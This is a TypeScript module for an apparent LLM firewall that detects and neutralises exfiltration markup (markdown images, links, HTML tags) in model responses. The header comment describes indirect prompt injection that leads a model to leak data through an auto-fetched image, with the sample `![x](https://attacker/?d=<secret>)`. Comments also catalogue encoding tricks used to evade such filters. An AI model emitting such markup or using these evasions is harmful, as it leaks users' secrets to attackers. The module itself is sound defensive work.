// Response-side exfiltration detection.
//
// A model whose context was poisoned (indirect prompt injection) often exfils
// data by emitting markup the CLIENT auto-renders. The classic zero-click vector
// is a markdown image — `![x](https://attacker/?d=<secret>)` — which the chat UI
// fetches immediately, leaking the query string to the attacker without the user
// ever clicking. Markdown/HTML links are the one-click variant. The firewall sees
// this in the model's RESPONSE, not the request, so it needs its own scan.
//
// This module is pure: it extracts candidate destinations from response text and
// asks an injected predicate whether each one is an exfil sink (the proxy backs
// that predicate with the existing UrlClassifier, so the allowlist, known-sink
// list, DGA and path-exfil heuristics are all reused). No network, no provider
// coupling — it scans the raw decoded body, so it works for every provider shape.

import { HTML_ENTITIES, HTML_LEGACY_ENTITIES } from './htmlEntities.js'

export interface ExfilFinding {
  /** The destination as the body holds it, so neutralizeExfil can find it. */
  url: string
  /** How the URL was embedded — markdown image is the highest concern (auto-fetched). */
  kind: 'markdown-image' | 'markdown-link' | 'html-image'
  reason: string
}

// Every destination is read the way a client reads it, then resolved against a
// base that no real sink uses. A relative destination lands on that base and is
// skipped; a scheme-relative `//host` resolves to https; a destination whose
// scheme is not http(s) is ignored (#580). Extraction therefore no longer
// requires a scheme prefix in the raw text: `https&#58;&#47;&#47;host`,
// `https:\host` and `\\host` all reach the same host in a browser.
const BASE = new URL('https://client.invalid/')
// A scheme: letters, then `:`. A destination without one is resolved against BASE.
const SCHEME_RE = /^[a-z][a-z\d+.-]*:/i
// `![alt](url)` and `[text](url)` are read from the `](` both share, in one
// pass (inlineDestinations). Patterns anchored on the opening bracket restarted
// at every `[` and ran to the end of the text when the markup never closed, on
// the thread serving every client: 6 s on 200 KB (GHSA-ggrw-cm2f-mh3c).
const BRACKET_RE = /!\[|\[|\]\(?/g
// Deep enough for any real nesting, and it keeps `[[[[...` from filling memory.
// Past it an inner bracket is not tracked, which can only mislabel a finding.
const MAX_BRACKET_DEPTH = 1024
// `[label]: url` — a link reference definition (#574). `![alt][label]` (and
// `![label]`) fetch its URL like an inline image, so it is reported as one.
// Any `]:` before a destination counts, whatever starts the line: a definition
// may sit in a blockquote or a list item, its label may hold escapes, and the
// body is often raw JSON with escaped line breaks, so recognising "a definition
// line" exactly as a renderer does is a parser differential waiting to happen.
// The destination may follow on the next line, after one line ending, raw or
// JSON-escaped. A JSON-escaped backslash (`\\`) is kept inside the destination;
// a lone escape (`\n`, `\t`) ends it, since it is a line break or a tab.
const MD_DEF_RE = /\]:[ \t]*(?:(?:\r?\n|\\r\\n|\\n)[ \t]*)?<?((?:[^\s>"\\]|\\[^\sntr"])+)/gi
// `<img ... src="url">` — HTML image (some renderers allow raw HTML). Each tag
// is read once, to its `>` outside quotes (imgTags), and its src taken from that
// tag alone. The value is read to its closing quote, whatever it holds: an
// attribute value may contain a tab or newline the URL parser strips (#580). In
// a raw JSON body the quote arrives escaped (`src=\"...\"`), and a backslash
// that is not before the quote is part of the value. Each alternative is
// unambiguous, so the scan stays linear (GHSA-983r-9gmc-f3xr).
// The tags that fetch or follow a URL: an image, a video or audio element (its
// poster and source), a source, and a link (its href, the one-click form, #674).
const TAG_OPEN_RE = /<(?:img|video|audio|source|a)\b/gi
// The attributes that name a URL. A srcset holds several, split by commas.
const ATTR_RE = /\b(src|poster|srcset|href)\s*=\s*(?:\\?"([^"\\]*(?:\\(?!")[^"\\]*)*)|\\?'([^'\\]*(?:\\(?!')[^'\\]*)*)|([^\s"'>\\]+))/gi
// One level of JSON string escapes, undone before the destination is read.
// A serializer may write any character as `\uXXXX` (Go escapes `&`, `<` and `>`;
// others escape `:` or `/`), so the escape is decoded as well as the short ones.
const JSON_ESCAPE_RE = /\\(?:u([\dA-Fa-f]{4})|([nrt"\\/]))/g
// A character reference in a markdown destination, as CommonMark reads one:
// always with its ';', 1-7 decimal or 1-6 hex digits, or a name up to the
// longest HTML defines (31 characters).
const MD_ENTITY_RE = /&(?:#(\d{1,7})|#x([\da-f]{1,6})|([a-z][a-z\d]{0,31}));/gi
// In an attribute value HTML reads more (its character reference state): a
// number of any length with or without the ';', and a legacy name
// (HTML_LEGACY_ENTITIES) without it unless '=' follows; the run of letters
// and digits after '&' is the name, so a letter or digit after a legacy name
// leaves it as written. Each match takes its whole run, so the scan stays
// linear (commit security review of #674).
const ATTR_ENTITY_RE = /&(?:#(\d+);?|#x([\da-f]+);?|([a-z][a-z\d]*)(;?))/gi
const REPLACEMENT_CHARACTER = String.fromCodePoint(0xfffd)
// A number in 0x80-0x9F is read as windows-1252, by HTML and by the entity
// decoders markdown renderers use: `&#153;` is a trademark sign, which IDNA
// folds to "tm" in a host, not a control character that fails the URL.
const WINDOWS_1252: ReadonlyMap<number, number> = new Map([
  [0x80, 0x20ac], [0x82, 0x201a], [0x83, 0x0192], [0x84, 0x201e], [0x85, 0x2026], [0x86, 0x2020], [0x87, 0x2021],
  [0x88, 0x02c6], [0x89, 0x2030], [0x8a, 0x0160], [0x8b, 0x2039], [0x8c, 0x0152], [0x8e, 0x017d], [0x91, 0x2018],
  [0x92, 0x2019], [0x93, 0x201c], [0x94, 0x201d], [0x95, 0x2022], [0x96, 0x2013], [0x97, 0x2014], [0x98, 0x02dc],
  [0x99, 0x2122], [0x9a, 0x0161], [0x9b, 0x203a], [0x9c, 0x0153], [0x9e, 0x017e], [0x9f, 0x0178],
])
// The names read before #674, in any case, as they were. Every other name is
// looked up case-sensitively in the HTML list (HTML_ENTITIES), as CommonMark
// and a browser do: `&commat;` writes an `@` that turns a trusted host into
// userinfo, `&wopf;` a letter IDNA folds into the host. Maps, not objects, so
// `&constructor;` is not a name.
const NAMED_ENTITY: ReadonlyMap<string, string> = new Map([
  ['colon', ':'], ['sol', '/'], ['bsol', '\\'], ['tab', '\t'], ['newline', '\n'], ['lpar', '('], ['rpar', ')'],
  ['quot', '"'], ['apos', "'"], ['amp', '&'], ['lt', '<'], ['gt', '>'],
])
// What a backslash escapes in CommonMark; before anything else it is literal.
const CM_ESCAPE_RE = /\\([!-/:-@[-`{-~])/g
const WHITESPACE_RE = /\s/
const STRIPPED_RE = /[\t\n\r]/g

function codePointText(code: number): string {
  if (code === 0 || code > 0x10ffff || (code >= 0xd800 && code <= 0xdfff)) return REPLACEMENT_CHARACTER
  return String.fromCodePoint(WINDOWS_1252.get(code) ?? code)
}

function numberText(dec: string | undefined, hex: string | undefined): string | undefined {
  if (dec !== undefined) return codePointText(parseInt(dec, 10))
  if (hex !== undefined) return codePointText(parseInt(hex, 16))
  return undefined
}

function decodeName(all: string, name: string): string {
  return HTML_ENTITIES.get(name) ?? NAMED_ENTITY.get(name.toLowerCase()) ?? all
}

function decodeMarkdownEntity(all: string, dec: string | undefined, hex: string | undefined, name: string): string {
  return numberText(dec, hex) ?? decodeName(all, name)
}

function decodeAttributeEntity(all: string, dec: string | undefined, hex: string | undefined, name: string, semicolon: string, offset: number, whole: string): string {
  const number = numberText(dec, hex)
  if (number !== undefined) return number
  if (semicolon) return decodeName(all, name)
  if (!HTML_LEGACY_ENTITIES.has(name) || whole.charAt(offset + all.length) === '=') return all
  return HTML_ENTITIES.get(name) ?? all
}

function decodeJsonEscape(_all: string, hex: string | undefined, short: string | undefined): string {
  if (hex !== undefined) return String.fromCharCode(parseInt(hex, 16))
  return short === 'n' ? '\n' : short === 'r' ? '\r' : short === 't' ? '\t' : (short ?? '')
}

/**
 * The destination as a client resolves its text before fetching it. One level
 * of JSON escapes is undone first (a raw body doubles its backslashes), then
 * entities. A markdown destination ends at its first whitespace, which
 * CommonMark reads before any entity is decoded. An attribute value keeps its
 * whitespace to the quote, and the URL parser strips tabs and line breaks from
 * it. A backslash that survives is a slash for http(s), and a CommonMark escape
 * is unescaped first. A markdown destination in `<...>` (`angle`) keeps its
 * spaces, which the URL parser encodes (#859). Linear in `raw`.
 */
export function normalizeDestination(raw: string, attribute: boolean, angle = false): string {
  let s = raw.replace(JSON_ESCAPE_RE, decodeJsonEscape)
  if (!attribute && !angle) {
    const end = s.search(WHITESPACE_RE)
    if (end >= 0) s = s.slice(0, end)
  }
  s = attribute ? s.replace(ATTR_ENTITY_RE, decodeAttributeEntity) : s.replace(MD_ENTITY_RE, decodeMarkdownEntity)
  if (!attribute) s = s.replace(CM_ESCAPE_RE, '$1')
  return s.replace(STRIPPED_RE, '').replace(/\\/g, '/')
}

const OPEN_PAREN = 40
const CLOSE_PAREN = 41
const LESS_THAN = 60
const GREATER_THAN = 62
const BACKSLASH = 92

function isSpace(code: number): boolean {
  return code === 32 || (code >= 9 && code <= 13)
}

function isControl(code: number): boolean {
  return code < 32 || code === 127
}

/**
 * The destination that starts at `from` (just after a `](`), read as
 * CommonMark 6.3 reads it, and the index after it. Leading whitespace is
 * skipped. `<...>` runs to its first unescaped `>`, spaces and parentheses
 * included, and stops at a line ending or `<`; `angle` says so, since its
 * spaces are part of the URL. Bare, it runs to whitespace, a control
 * character or the `)` that closes the link, past balanced pairs, `>` and
 * backslash-escaped characters (#859: stopping at the first `)` left
 * `p(1)?secret=...` unread). One pass, so linear.
 */
function readDestination(text: string, from: number): { url: string; end: number; angle: boolean } {
  let i = from
  while (i < text.length && isSpace(text.charCodeAt(i))) i++
  if (text.charCodeAt(i) === LESS_THAN) {
    const start = ++i
    for (; i < text.length; i++) {
      const c = text.charCodeAt(i)
      if (c === GREATER_THAN || c === LESS_THAN || c === 10 || c === 13) break
      if (c === BACKSLASH && i + 1 < text.length && text.charCodeAt(i + 1) !== 10 && text.charCodeAt(i + 1) !== 13) i++
    }
    return { url: text.slice(start, i), end: i, angle: true }
  }
  const start = i
  let depth = 0
  for (; i < text.length; i++) {
    const c = text.charCodeAt(i)
    if (isSpace(c) || isControl(c)) break
    if (c === BACKSLASH) {
      if (i + 1 < text.length && !isSpace(text.charCodeAt(i + 1))) i++
    } else if (c === OPEN_PAREN) {
      depth++
    } else if (c === CLOSE_PAREN) {
      if (depth === 0) break
      depth--
    }
  }
  return { url: text.slice(start, i), end: i, angle: false }
}

/**
 * Every destination after a `](`, each read once: linear in `text`. A `](`
 * inside a destination that has not ended opens another one, so each of those
 * pieces is returned as well: a client that gives up on the outer markup may
 * still render the inner, and rereading from each `](` to the end of the run
 * would be quadratic. An image is one whose own opening bracket is `![`.
 */
function inlineDestinations(text: string): { url: string; image: boolean; angle: boolean }[] {
  const found: { url: string; image: boolean; angle: boolean }[] = []
  const open: boolean[] = []
  BRACKET_RE.lastIndex = 0
  for (let m = BRACKET_RE.exec(text); m !== null; m = BRACKET_RE.exec(text)) {
    const token = m[0]
    if (token === '[' || token === '![') {
      if (open.length < MAX_BRACKET_DEPTH) open.push(token === '![')
      continue
    }
    const image = open.pop() === true
    if (token === ']') continue
    const { url, end, angle } = readDestination(text, BRACKET_RE.lastIndex)
    BRACKET_RE.lastIndex = end
    found.push({ url, image, angle })
    if (url.includes('](')) {
      // Each piece is read on its own, so the pieces together are read once.
      for (const inner of url.split('](')) {
        const piece = readDestination(inner, 0)
        found.push({ url: piece.url, image, angle: piece.angle })
      }
    }
  }
  return found
}

/** The text of each tag in TAG_OPEN_RE, each read once: linear in `text`. */
function mediaTags(text: string): string[] {
  const tags: string[] = []
  TAG_OPEN_RE.lastIndex = 0
  for (let m = TAG_OPEN_RE.exec(text); m !== null; m = TAG_OPEN_RE.exec(text)) {
    let i = m.index + m[0].length
    let quote = ''
    for (; i < text.length; i++) {
      const c = text[i]
      if (quote) { if (c === quote) quote = '' }
      else if (c === '"' || c === "'") quote = c
      else if (c === '>') break
    }
    tags.push(text.slice(m.index, i + 1))
    TAG_OPEN_RE.lastIndex = i + 1
  }
  return tags
}

/** The host and path a client would fetch for `raw`, or null when it is not http(s). */
function resolveDestination(raw: string, attribute: boolean, angle = false): { hostname: string; path: string } | null {
  // Most destinations in a long body are empty or relative, and a parse that
  // throws costs far more than one that does not, so both are decided first.
  const text = normalizeDestination(raw, attribute, angle)
  if (!text) return null
  try {
    // Absolute first: `https:/host` with no base is https://host, while resolved
    // against an https base it would be a same-site path (#580). Only a
    // destination with no scheme (`/x`, `//host`) takes the base.
    const url = SCHEME_RE.test(text) ? new URL(text) : new URL(text, BASE)
    if (url.protocol !== 'https:' && url.protocol !== 'http:') return null
    if (url.hostname === BASE.hostname) return null
    return { hostname: url.hostname, path: url.pathname + url.search }
  } catch {
    return null
  }
}

/**
 * Scan response text for exfiltration markup.
 *
 * @param text       the decoded model response (raw JSON/SSE text is fine — URLs
 *                   live inside the text fields and are matched literally)
 * @param isExfil    predicate deciding whether a (hostname, path) is an exfil
 *                   sink; backed by UrlClassifier in production
 * @returns deduped findings, markdown images first (highest concern)
 */
export function scanResponseExfil(
  text: string,
  isExfil: (hostname: string, path: string) => boolean,
): ExfilFinding[] {
  if (!text) return []
  const findings: ExfilFinding[] = []
  const seen = new Set<string>()

  const judge = (url: string, kind: ExfilFinding['kind'], attribute = kind === 'html-image', angle = false) => {
    const parsed = resolveDestination(url, attribute, angle)
    if (parsed && isExfil(parsed.hostname, parsed.path)) {
      const key = kind + '|' + url
      if (!seen.has(key)) {
        seen.add(key)
        findings.push({ url, kind, reason: `${kind} points at an exfiltration destination (${parsed.hostname})` })
      }
    }
  }
  const scan = (re: RegExp, kind: ExfilFinding['kind'], input = text) => {
    re.lastIndex = 0
    for (let m = re.exec(input); m !== null; m = re.exec(input)) {
      const url = m.slice(1).find(g => g)
      if (url) judge(url, kind)
      if (m.index === re.lastIndex) re.lastIndex++
    }
  }

  // Each attribute value is an attribute, so its tabs and line breaks are
  // stripped as the parser strips them. A srcset is judged candidate by candidate.
  const scanAttributes = (tag: string) => {
    ATTR_RE.lastIndex = 0
    for (let m = ATTR_RE.exec(tag); m !== null; m = ATTR_RE.exec(tag)) {
      const value = m[2] ?? m[3] ?? m[4] ?? ''
      const name = (m[1] ?? '').toLowerCase()
      if (name === 'srcset') {
        for (const candidate of value.split(',')) {
          const url = candidate.trim().split(/\s/)[0] ?? ''
          if (url) judge(url, 'html-image')
        }
      } else if (value) {
        judge(value, name === 'href' ? 'markdown-link' : 'html-image', true)
      }
      if (m.index === ATTR_RE.lastIndex) ATTR_RE.lastIndex++
    }
  }

  const inline = inlineDestinations(text)
  for (const d of inline) if (d.image) judge(d.url, 'markdown-image', false, d.angle)
  scan(MD_DEF_RE, 'markdown-image')
  for (const tag of mediaTags(text)) scanAttributes(tag)
  for (const d of inline) if (!d.image) judge(d.url, 'markdown-link', false, d.angle)
  return findings
}

const EXFIL_PLACEHOLDER = 'llm-fw-blocked-exfil-url'

/**
 * Neutralize exfil URLs in a (buffered) response body by replacing each offending
 * URL with an inert placeholder, keeping the surrounding text/JSON intact so the
 * agent still receives a valid turn — just without the auto-fetch.
 */
export function neutralizeExfil(body: string, findings: readonly ExfilFinding[]): string {
  let out = body
  for (const f of findings) {
    out = out.split(f.url).join(EXFIL_PLACEHOLDER)
  }
  return out
}

/** The keys whose string values a client renders as the model's text. */
export const RENDERED_KEYS: ReadonlySet<string> = new Set(['text', 'thinking', 'content', 'refusal', 'delta', 'output'])

interface TextField { holder: Record<string, unknown>; key: string; text: string }

/**
 * Every string a client renders in a parsed JSON body: the value of a
 * RENDERED_KEYS key, at any depth. Walked with an explicit stack, so a deeply
 * nested body cannot overflow the call stack.
 */
function renderedFields(root: unknown): TextField[] {
  const fields: TextField[] = []
  const stack: unknown[] = [root]
  while (stack.length) {
    const node = stack.pop()
    if (Array.isArray(node)) {
      for (const item of node) {
        stack.push(item)
      }
      continue
    }
    if (node === null || typeof node !== 'object') continue
    const holder = node as Record<string, unknown>
    for (const [key, value] of Object.entries(holder)) {
      if (typeof value === 'string') { if (RENDERED_KEYS.has(key)) fields.push({ holder, key, text: value }) }
      else if (value !== null && typeof value === 'object') stack.push(value)
    }
  }
  return fields
}

function parseJson(body: string): unknown {
  try { return JSON.parse(body) } catch { return undefined }
}

/** A destination as the raw body holds it, with its JSON escapes undone. */
function unescaped(raw: string): string {
  try { return JSON.parse(`"${raw}"`) as string } catch { return raw }
}

/**
 * Scan the decoded text fields of a buffered JSON body (#580 step 4).
 *
 * scanResponseExfil reads the raw body, where a serializer may have escaped
 * the markup (Go writes `<` and `&` as `\u003c` and `\u0026`). The client
 * renders the decoded string, so that is what is read here. Returns only
 * what `known` (the raw-body findings) does not already hold; an empty list
 * when the body is not JSON.
 */
export function scanJsonTextFields(
  body: string,
  isExfil: (hostname: string, path: string) => boolean,
  known: readonly ExfilFinding[],
): ExfilFinding[] {
  const parsed = parseJson(body)
  if (parsed === undefined) return []
  const seen = new Set(known.map(f => unescaped(f.url)))
  const findings: ExfilFinding[] = []
  for (const field of renderedFields(parsed)) {
    for (const f of scanResponseExfil(field.text, isExfil)) {
      if (seen.has(f.url)) continue
      seen.add(f.url)
      findings.push(f)
    }
  }
  return findings
}

/**
 * Block mode on a buffered JSON body: replace the raw-body findings, then
 * read the decoded text fields again and rewrite whatever a client would
 * still render there. The second pass is what covers markup a serializer
 * escaped (Go's `\u003cimg`), which the raw scan does not see as a tag.
 * A body with nothing left, or that is not JSON, keeps its exact bytes.
 */
export function neutralizeJsonExfil(
  body: string,
  isExfil: (hostname: string, path: string) => boolean,
  raw: readonly ExfilFinding[],
): string {
  const out = neutralizeExfil(body, raw)
  const parsed = parseJson(out)
  if (parsed === undefined) return out
  const fields = renderedFields(parsed)
  let changed = false
  for (const field of fields) {
    let text = field.text
    for (const f of scanResponseExfil(field.text, isExfil)) text = text.split(f.url).join(EXFIL_PLACEHOLDER)
    if (text !== field.text) { field.holder[field.key] = text; changed = true }
  }
  return changed ? JSON.stringify(parsed) : out
}
